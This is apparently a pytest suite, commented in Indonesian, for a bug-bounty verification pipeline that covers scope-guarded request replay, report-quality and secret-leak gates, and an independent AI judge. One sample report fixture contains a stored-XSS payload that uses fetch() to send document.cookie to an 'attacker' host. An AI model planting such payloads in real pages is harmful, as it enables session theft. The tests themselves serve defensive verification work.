"""Tes N3: verifier replay, gate deterministik, hakim independen.

Fokus pembuktian:
- replay ke host di luar scope TIDAK mengirim request sama sekali;
- tidak ada jalur ke `valid` tanpa proof + raw_rr (API maupun DB);
- gate menahan temuan yang belum layak tanpa mengubah status;
- hakim menolak berjalan bila lane-nya sama dengan worker.
"""

import json

import httpx
import pytest

import controlplane.db.conn as conn_mod
from controlplane.api.auth import create_token
from controlplane.db import migrate as migrate_mod
from controlplane.db.seed import seed_switches
from controlplane.db.transitions import TransitionError, transition_finding
from controlplane.verifier import gates, judge, replay

RAW_OK = (
    "GET /api/user?user_id=2 HTTP/1.1\n"
    "Host: app.example.com\n"
    "Cookie: session=abc\n"
    "\n"
)
POC_OK = (
    "## Title\n\nIDOR in /api/user allows reading other users' data\n\n"
    "## Summary\n\n"
    "Replay GET https://app.example.com/api/user?user_id=2 dengan cookie korban "
    "menghasilkan 200 dan body berisi email user lain. parameter: user_id. "
    "Tidak ada cek ownership di handler — ID arbitrer diterima.\n\n"
    "## Vulnerable Component & Prerequisites\n\n"
    "- Asset: https://app.example.com\n"
    "- Vulnerable Location: GET /api/user (parameter user_id)\n"
    "- Attacker Role: unauthenticated dengan cookie sesi yang didapat\n\n"
    "## Steps to Reproduce\n\n"
    "1. Replay request di atas dengan cookie korban, amati body\n\n"
    "## Impact\n\n"
    "1. Kirim GET /api/user?user_id=2 (EVIDENCE: response 200 berisi email user lain)\n\n"
    "Attacker profile:\n"
    "  Position: unauthenticated internet user dengan cookie bocor\n"
    "  Prerequisites: cookie sesi korban\n"
    "  Capability: baca profil user lain\n"
    "  NOT assumed: akses admin, kredensial korban selain cookie\n"
    "  First realistic step: replay GET dengan user_id lain\n\n"
    "## What is Disclosed / Extracted\n\n"
    "Email + nama user lain dari body response.\n\n"
    "## Remediation\n\n"
    "Cek ownership user_id di handler /api/user.\n"
)


@pytest.fixture()
def db(tmp_path, monkeypatch):
    monkeypatch.setattr(conn_mod, "DB_PATH", str(tmp_path / "n3.db"))
    conn_mod._local.con = None
    migrate_mod.migrate()
    seed_switches()
    con = conn_mod.get_conn()
    con.execute(
        "INSERT INTO targets (id, program_name, platform, asset_type, primary_host, in_scope_hosts)"
        " VALUES ('t1','Uji','independent','web','app.example.com','[\"*.example.com\"]')")
    con.execute(
        "INSERT INTO findings (id, target_id, title, bug_class, severity, status,"
        " poc_markdown, raw_request_response) VALUES"
        " ('f1','t1','IDOR /api/user','idor','high','verifying',?,?)", (POC_OK, RAW_OK))
    con.commit()
    return con


# --- replay: scope guard -----------------------------------------------------

def test_replay_out_of_scope_sends_nothing():
    """Hard rule #5: host luar scope -> request TIDAK dikirim."""
    calls = []

    def handler(request):
        calls.append(str(request.url))
        return httpx.Response(200, text="bocor")

    target = {"id": "t1", "in_scope_hosts": '["*.example.com"]'}
    finding = {"id": "f1", "raw_request_response":
               "GET /x HTTP/1.1\nHost: evil.com\n\n"}

    with pytest.raises(replay.ReplayRefused) as exc:
        replay.replay_finding(finding, target,
                              transport=httpx.MockTransport(handler))
    assert exc.value.reason == "out_of_scope"
    assert calls == [], "tidak boleh ada request ke host luar scope"


def test_replay_userinfo_host_refused():
    calls = []
    target = {"id": "t1", "in_scope_hosts": '["*.example.com"]'}
    finding = {"id": "f1", "raw_request_response":
               "GET /x HTTP/1.1\nHost: user@evil.com\n\n"}
    with pytest.raises(replay.ReplayRefused):
        replay.replay_finding(finding, target,
                              transport=httpx.MockTransport(lambda r: calls.append(r)))
    assert calls == []


def test_replay_in_scope_fills_proof():
    def handler(request):
        return httpx.Response(200, text='{"email":"korban@x.com"}')

    target = {"id": "t1", "in_scope_hosts": '["*.example.com"]'}
    finding = {"id": "f1", "raw_request_response": RAW_OK}
    result = replay.replay_finding(finding, target,
                                   transport=httpx.MockTransport(handler))

    assert result.status_code == 200
    assert result.target_host == "app.example.com"
    assert "replay HTTP 200" in result.proof
    assert result.proof.strip()
    assert result.raw_request_response.strip()


def test_replay_missing_raw_request_refused():
    with pytest.raises(replay.ReplayRefused) as exc:
        replay.replay_finding({"id": "f1", "raw_request_response": None},
                              {"id": "t1", "in_scope_hosts": "[]"})
    assert exc.value.reason == "no_raw_request_response"


def test_replay_redacts_secrets_in_stored_evidence():
    def handler(request):
        return httpx.Response(200, text="token=eyJhbGciOiJIUzI1NiJ9.abcdefghij.klmnopqrst")

    target = {"id": "t1", "in_scope_hosts": '["*.example.com"]'}
    result = replay.replay_finding({"id": "f1", "raw_request_response": RAW_OK},
                                   target, transport=httpx.MockTransport(handler))
    assert "eyJhbGciOiJIUzI1NiJ9" not in result.raw_request_response


# --- gate --------------------------------------------------------------------

def test_gates_pass_on_solid_finding():
    finding = {"id": "f1", "target_id": "t1", "title": "IDOR /api/user",
               "bug_class": "idor", "status": "verifying",
               "poc_markdown": POC_OK, "raw_request_response": RAW_OK}
    out = gates.run_gates(finding, {"target": {"id": "t1", "status": "active"}})
    assert out["passed"] is True, out["blocked_by"]
    assert set(out["gates"]) == set(gates.GATE_NAMES)


def test_gate_quarantine_blocks_quarantined_target():
    verdict = gates.gate_quarantine({"id": "f1"}, {"target": {"status": "quarantined"}})
    assert verdict.passed is False
    assert verdict.reason == "target_quarantined"


def test_gate_novelty_blocks_duplicate():
    finding = {"id": "f1", "target_id": "t1", "title": "IDOR  on /api/user",
               "bug_class": "idor", "status": "verifying"}
    others = [{"id": "f9", "target_id": "t1", "title": "idor on /api/user",
               "bug_class": "idor", "status": "valid"}]
    verdict = gates.gate_novelty(finding, {"existing_findings": others})
    assert verdict.passed is False
    assert verdict.detail["duplicate_of"] == "f9"


def test_gate_ledger_blocks_resubmission():
    verdict = gates.gate_ledger({"id": "f1"},
                                {"submission_ledger": [{"finding_id": "f1", "id": "s1"}]})
    assert verdict.passed is False
    assert verdict.reason == "already_submitted"


def test_gate_credential_blocks_raw_secret():
    finding = {"id": "f1", "poc_markdown": "pakai key sk-abcdefghijklmnopqrstuvwxyz"}
    verdict = gates.gate_credential(finding, {})
    assert verdict.passed is False
    assert verdict.reason == "raw_secret_present"
    # detail tidak boleh membocorkan nilainya
    assert "sk-abcdefghijklmnopqrstuvwxyz" not in json.dumps(verdict.detail)


def test_gate_template_blocks_placeholder_poc():
    verdict = gates.gate_template({"poc_markdown": "TODO: isi bukti di sini"}, {})
    assert verdict.passed is False
    assert verdict.reason == "placeholder_detected"


def test_gate_template_blocks_short_poc():
    verdict = gates.gate_template({"poc_markdown": "poc pendek"}, {})
    assert verdict.passed is False
    assert verdict.reason == "poc_too_short"


# --- template submission (G10 versi pipeline) ---------------------------------

def _full_report() -> str:
    return (
        "## Title\n\nStored XSS in profile bio allows session theft\n\n"
        "## Summary\n\nBio field di /api/v1/profile merender input tanpa escape. "
        "Payload tersimpan lalu dieksekusi di browser viewer profil. "
        "PoC membuktikan cookie sesi terkirim ke endpoint penyerang.\n\n"
        "## Vulnerable Component & Prerequisites\n\n"
        "- Asset: https://target.example.com\n"
        "- Vulnerable Location: POST /api/v1/profile (field bio)\n"
        "- Attacker Role: authenticated free user\n\n"
        "## Steps to Reproduce\n\n"
        "1. Login sebagai USER_A, set bio ke `<img src=x onerror=fetch('https://attacker/'+document.cookie)>`\n"
        "2. Login USER_B, buka profil USER_A\n\n"
        "## Impact\n\n"
        "1. USER_A menyimpan payload XSS (EVIDENCE: request POST /api/v1/profile status 200)\n"
        "2. USER_B membuka profil, payload dieksekusi (EVIDENCE: access log attacker menerima cookie)\n\n"
        "Attacker profile:\n"
        "  Position: authenticated free user\n"
        "  Prerequisites: akun gratis di target\n"
        "  Capability: kirim request arbitrary, terima callback di server sendiri\n"
        "  NOT assumed: kredensial korban, akses admin, MITM\n"
        "  First realistic step: set bio berisi payload\n\n"
        "## What is Disclosed / Extracted\n\n"
        "Cookie sesi viewer profil (document.cookie) — bukan data arbitrer.\n\n"
        "## Remediation\n\n"
        "Escape output bio di /api/v1/profile; tambahkan CSP nonce.\n"
    )


def test_gate_template_report_lengkap_lolos():
    verdict = gates.gate_template({"poc_markdown": _full_report()}, {})
    assert verdict.passed is True, verdict.detail
    assert verdict.reason == "ok"


def test_gate_template_setiap_section_wajib_hilang_ditolak():
    expected_keys = {"Title": "title", "Summary": "summary",
                     "Vulnerable Component": "component",
                     "Steps to Reproduce": "steps", "Impact": "impact",
                     "Remediation": "remediation"}
    for section, key in expected_keys.items():
        poc = _full_report().replace(f"## {section}", f"## X{section}")
        verdict = gates.gate_template({"poc_markdown": poc}, {})
        assert verdict.passed is False, f"section {section} harus dianggap hilang"
        assert verdict.reason == "missing_section"
        assert key in verdict.detail["missing"]


def test_gate_template_advisory_hilang_tetap_lolos():
    poc = _full_report().replace("## What is Disclosed / Extracted", "## Bukti")
    verdict = gates.gate_template({"poc_markdown": poc}, {})
    assert verdict.passed is True, verdict.detail
    assert "what_is_disclosed" in verdict.detail["advisory_missing"]


def test_gate_template_impact_tanpa_evidence_ditolak():
    poc = _full_report().replace("(EVIDENCE: request POST /api/v1/profile status 200)", "")
    verdict = gates.gate_template({"poc_markdown": poc}, {})
    assert verdict.passed is False
    assert verdict.reason == "impact_steps_missing_evidence"


def test_gate_template_not_demonstrated_ditolak():
    poc = _full_report().replace("EVIDENCE: request POST /api/v1/profile status 200",
                                 "NOT DEMONSTRATED: belum diuji")
    verdict = gates.gate_template({"poc_markdown": poc}, {})
    assert verdict.passed is False
    assert verdict.reason == "not_demonstrated_in_impact"


def test_gate_template_attacker_profile_hilang_ditolak():
    poc = _full_report().replace(
        "Attacker profile:\n"
        "  Position: authenticated free user\n"
        "  Prerequisites: akun gratis di target\n"
        "  Capability: kirim request arbitrary, terima callback di server sendiri\n"
        "  NOT assumed: kredensial korban, akses admin, MITM\n"
        "  First realistic step: set bio berisi payload\n", "")
    verdict = gates.gate_template({"poc_markdown": poc}, {})
    assert verdict.passed is False
    assert verdict.reason == "attacker_profile_missing"


def test_gate_template_attacker_profile_tanpa_not_assumed_ditolak():
    poc = _full_report().replace("  NOT assumed: kredensial korban, akses admin, MITM\n", "")
    verdict = gates.gate_template({"poc_markdown": poc}, {})
    assert verdict.passed is False
    assert verdict.reason == "attacker_profile_incomplete"
    assert verdict.detail["field"] == "not_assumed"


def test_gate_evidence_locus_blocks_vague_evidence():
    verdict = gates.gate_evidence_locus(
        {"poc_markdown": "ada bug di aplikasi, cukup jelas", "raw_request_response": ""}, {})
    assert verdict.passed is False
    assert verdict.reason == "no_locus"


def test_failed_gate_does_not_change_status(db):
    """Gate gagal: status finding TETAP verifying (bukan valid)."""
    finding = dict(db.execute("SELECT * FROM findings WHERE id='f1'").fetchone())
    finding["poc_markdown"] = "TODO isi nanti"
    out = gates.run_gates(finding, {})
    assert out["passed"] is False
    status = db.execute("SELECT status FROM findings WHERE id='f1'").fetchone()["status"]
    assert status == "verifying"


# --- invarian valid ----------------------------------------------------------

def test_transition_valid_without_proof_fails(db):
    db.execute("UPDATE findings SET verification_proof=NULL WHERE id='f1'")
    db.commit()
    with pytest.raises(TransitionError):
        transition_finding(db, row_id="f1", from_status="verifying",
                           to_status="valid", actor="verifier", trigger="test")


def test_transition_valid_without_raw_rr_fails(db):
    db.execute("UPDATE findings SET verification_proof='p', raw_request_response=NULL"
               " WHERE id='f1'")
    db.commit()
    with pytest.raises(TransitionError):
        transition_finding(db, row_id="f1", from_status="verifying",
                           to_status="valid", actor="verifier", trigger="test")


def test_transition_valid_with_both_succeeds_and_sets_verified_at(db):
    db.execute("UPDATE findings SET verification_proof='replay 200' WHERE id='f1'")
    db.commit()
    transition_finding(db, row_id="f1", from_status="verifying",
                       to_status="valid", actor="verifier", trigger="test")
    row = db.execute("SELECT status, verified_at FROM findings WHERE id='f1'").fetchone()
    assert row["status"] == "valid"
    assert row["verified_at"] is not None


def test_db_check_blocks_valid_without_proof_directly(db):
    """Bahkan UPDATE langsung ditolak DB CHECK (bukan hanya kode)."""
    import sqlite3
    with pytest.raises(sqlite3.IntegrityError):
        db.execute("UPDATE findings SET status='valid' WHERE id='f1'")
        db.commit()


# --- hakim independen --------------------------------------------------------

def _gates_ok():
    return {"passed": True, "gates": {}, "blocked_by": []}


def test_judge_refuses_same_provider():
    with pytest.raises(judge.JudgeRefused) as exc:
        judge.judge_finding({"id": "f1"}, _gates_ok(), lambda p: "{}",
                            judge_provider_id="p1", judge_model_id="m-a",
                            worker_provider_id="p1", worker_model_id="m-b")
    assert exc.value.reason == "judge_shares_lane_with_worker"


def test_judge_refuses_same_model():
    with pytest.raises(judge.JudgeRefused):
        judge.judge_finding({"id": "f1"}, _gates_ok(), lambda p: "{}",
                            judge_provider_id="p2", judge_model_id="m-sama",
                            worker_provider_id="p1", worker_model_id="m-sama")


def test_judge_refuses_when_gates_failed():
    with pytest.raises(judge.JudgeRefused) as exc:
        judge.judge_finding({"id": "f1"}, {"passed": False, "gates": {},
                                           "blocked_by": ["template"]},
                            lambda p: "{}",
                            judge_provider_id="p2", judge_model_id="mj",
                            worker_provider_id="p1", worker_model_id="mw")
    assert exc.value.reason == "gates_failed"


def test_judge_runs_with_different_lane_and_parses_json():
    out = judge.judge_finding(
        {"id": "f1", "title": "IDOR", "bug_class": "idor", "severity": "high",
         "poc_markdown": POC_OK, "raw_request_response": RAW_OK},
        _gates_ok(),
        lambda prompt: '```json\n{"decision":"valid","confidence":0.9,'
                       '"rationale":"bukti cukup"}\n```',
        judge_provider_id="p2", judge_model_id="mj",
        worker_provider_id="p1", worker_model_id="mw")
    assert out.decision == "valid"
    assert out.confidence == pytest.approx(0.9)


def test_judge_low_confidence_downgrades_to_invalid():
    out = judge.judge_finding(
        {"id": "f1", "poc_markdown": POC_OK},
        _gates_ok(),
        lambda p: '{"decision":"valid","confidence":0.2,"rationale":"ragu"}',
        judge_provider_id="p2", judge_model_id="mj",
        worker_provider_id="p1", worker_model_id="mw")
    assert out.decision == "invalid"


def test_judge_garbage_output_is_invalid_not_crash():
    out = judge.judge_finding(
        {"id": "f1", "poc_markdown": POC_OK}, _gates_ok(),
        lambda p: "maaf saya tidak bisa",
        judge_provider_id="p2", judge_model_id="mj",
        worker_provider_id="p1", worker_model_id="mw")
    assert out.decision == "invalid"


def test_judge_never_touches_network(db):
    """Hakim adalah callable yang disuntikkan; tidak ada klien HTTP di sini."""
    called = []

    def fake_judge(prompt):
        called.append(prompt)
        return '{"decision":"invalid","confidence":0.9,"rationale":"x"}'

    judge.judge_finding({"id": "f1", "poc_markdown": POC_OK}, _gates_ok(), fake_judge,
                        judge_provider_id="p2", judge_model_id="mj",
                        worker_provider_id="p1", worker_model_id="mw")
    assert len(called) == 1


def test_api_token_roles_exist_for_verifier(db):
    token, row = create_token("v1", "verifier")
    assert token and row["role"] == "verifier"


# --- regresi: cookie/authorization di PoC bukan pelanggaran ------------------

def test_gate_credential_allows_cookie_header_in_poc():
    """PoC yang baik HARUS menampilkan `Cookie:`; itu bukan rahasia bocor.

    Regresi nyata: gate lama memakai pola redaksi `cookie:` sehingga setiap
    temuan yang menyertakan header Cookie tertahan (false positive).
    """
    finding = {"id": "f1",
               "raw_request_response": "GET /x HTTP/1.1\nHost: a.example.com\n"
                                       "Cookie: session=abc\n",
               "poc_markdown": POC_OK}
    assert gates.gate_credential(finding, {}).passed is True


def test_gate_credential_allows_authorization_scheme_word():
    finding = {"raw_request_response": "GET /x HTTP/1.1\nHost: a.example.com\n"
                                       "Authorization: Bearer <token-disimpan-di-secret-ref>\n"}
    assert gates.gate_credential(finding, {}).passed is True


def test_gate_credential_still_blocks_real_jwt():
    finding = {"raw_request_response": "Authorization: Bearer "
                                       "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop"}
    assert gates.gate_credential(finding, {}).passed is False


def test_gate_credential_blocks_long_session_cookie():
    finding = {"raw_request_response": "Cookie: session=" + "a1B2c3D4" * 6 + "\n"}
    assert gates.gate_credential(finding, {}).passed is False
